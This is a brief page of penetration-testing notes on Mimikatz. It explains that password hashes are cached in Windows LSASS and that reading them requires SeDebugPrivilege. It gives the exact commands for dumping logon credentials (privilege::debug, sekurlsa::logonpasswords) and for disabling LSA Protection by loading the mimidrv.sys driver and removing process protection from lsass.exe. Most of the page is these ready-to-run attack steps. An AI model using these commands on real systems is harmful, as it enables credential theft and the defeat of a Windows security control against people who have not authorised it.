# Mimikatz

* Password hashes are cached in the **LSASS** (**Local Security Authority Subsystem Service**)
* Even you run _**mimikatz**_ as elevated command prompt, we still fail
  * The user has to have _**SeDebugPrivilege**_
    * Call _**AdjustTokenPrivileges**_ Win32 API

```bash
C:\Users\vuln\Downloads\mimikatz-master\x64\>mimikatz.exe

mimikatz # privilege::debug
Privilege '20' OK

mimikatz # sekurlsa::logonpasswords
    
```

## LSA Protection

* _**PPL**_ - **Protected Process Light**
  * A process runs at SYSTEM integrity cannot access or modify the memory space of a process executing at SYSTEM integrity with PPL enabled
  * **HKLM \ SYSTEM \ CurrentControlSet \ Control \ Lsa** is set 1 to enable it
* The user has _**SeLoadDriverPrivilege**_ could load _**mimidrv.sys**_ to disable it

<pre class="language-bash"><code class="lang-bash">C:\Users\vuln\Downloads\mimikatz-master\x64\>mimikatz.exe

mimikatz # privilege::debug
Privilege '20' OK

# To load mimidrv.sys driver using !+
mimikatz # !+

<strong># To remove PPL protection using !processprotect
</strong><strong>mimikatz # !processprotect /process:lsass.exe /remove
</strong></code></pre>
